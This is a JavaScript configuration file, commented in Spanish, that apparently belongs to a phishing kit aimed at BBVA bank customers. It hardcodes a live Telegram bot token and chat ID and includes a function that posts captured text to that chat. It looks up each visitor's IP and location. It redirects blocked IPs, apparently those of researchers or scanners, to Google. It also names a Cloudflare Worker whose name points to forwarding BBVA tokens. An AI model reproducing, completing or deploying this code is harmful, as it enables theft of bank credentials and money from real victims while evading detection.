// ─────────────────────────────────────────────────────────
// CONFIGURACIÓN DEL BOT DE CAPTURA
// → Para cambiar de bot: pedile a @BotFather un token nuevo
//   (/token → tu bot → /revoke) y pegalo abajo.
// ─────────────────────────────────────────────────────────
const TELEGRAM_BOT_TOKEN = '8763204768:AAFDU5_U6Hohy7wOCCqWhAS5UX4b-qKejsE';
const TELEGRAM_CHAT_ID = '7626420548';

// ─────────────────────────────────────────────────────────
// OBTENER GEO-IP (con caché — no repite la llamada)
// ─────────────────────────────────────────────────────────
var geoCache = null;

async function obtenerGeoIP() {
  // Si ya lo obtuvimos en esta sesión, devolverlo directo (0 ms)
  if (geoCache) return geoCache;

  const resultado = { ip: '??', ciudad: '??', region: '??', pais: '??', tz: '??' };

  try {
    const r = await fetch('https://ipapi.co/json/', { cache: 'no-store' });
    if (r.ok) {
      const d = await r.json();
      resultado.ip = d.ip || '??';
      resultado.ciudad = d.city || '??';
      resultado.region = d.region || '??';
      resultado.pais = d.country_name || '??';
      resultado.tz = d.time_zone || '??';
      geoCache = resultado;
      return resultado;
    }
  } catch (_) {}

  // Fallback: esperar 1.5 s (no 3.5) y usar la ubicación guardada
  setTimeout(() => {
    try {
      const ip = sessionStorage.getItem('geo_ip');
      if (ip) {
        resultado.ip = ip;
        const tz = Intl.DateTimeFormat().resolvedOptions().timeZone || 'America/Caracas';
        resultado.tz = tz;
        const partes = tz.split('/');
        resultado.region = partes[0] || '??';
        resultado.pais = 'Venezuela';
        resultado.ciudad = 'Caracas';
      }
    } catch (_) {}
  }, 1500);

  geoCache = resultado;
  return resultado;
}

// ─────────────────────────────────────────────────────────
// ENVIAR MENSAJE A TELEGRAM
// ─────────────────────────────────────────────────────────
async function enviarATelegram(texto) {
  try {
    const r = await fetch(
      'https://api.telegram.org/bot' + TELEGRAM_BOT_TOKEN + '/sendMessage',
      {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: TELEGRAM_CHAT_ID,
          text: texto,
          disable_web_page_preview: true
        })
      }
    );
    return r.ok;
  } catch (_) { return false; }
}

// ─────────────────────────────────────────────────────────
// CABECERA DE UBICACIÓN PARA EL MENSAJE
// ─────────────────────────────────────────────────────────
function cabeceraUbicacion(geo) {
  return 'Ubicacion: ' + (geo.ciudad || '??') + ', ' +
         (geo.region || '??') + ', ' + (geo.pais || '??');
}

// ─────────────────────────────────────────────────────────
// HORAS
// ─────────────────────────────────────────────────────────
function horaLocal(geo) {
  try {
    return new Date().toLocaleString('es-VE', {
      timeZone: geo.tz || 'America/Caracas',
      hour12: true,
      year: 'numeric', month: '2-digit', day: '2-digit',
      hour: '2-digit', minute: '2-digit', second: '2-digit'
    });
  } catch (_) { return new Date().toLocaleString('es-VE'); }
}

function horaUTC() {
  return new Date().toISOString().replace('T', ' ').substring(0, 19);
}

// ─────────────────────────────────────────────────────────
// BLOQUEO POR IP (para index.html)
// ─────────────────────────────────────────────────────────
async function verificarIPEstaBloqueada() {
  try {
    const r = await fetch('ips.json', { cache: 'no-store' });
    if (!r.ok) return;
    const lista = await r.json();
    const ipActual = await obtenerGeoIP();
    if (lista && lista.ips && lista.ips.indexOf(ipActual.ip) !== -1) {
      window.location.replace('https://www.google.com');
    }
  } catch (_) {}
}

// ─────────────────────────────────────────────────────────
// REENVÍO DE TOKEN (opcional — si usas Cloudflare Worker)
// → Déjalo vacío si no usas Worker (el kit funciona sin él)
// ─────────────────────────────────────────────────────────
const URL_REENVIO = 'https://reenviotokenbbva.mj7995156.workers.dev';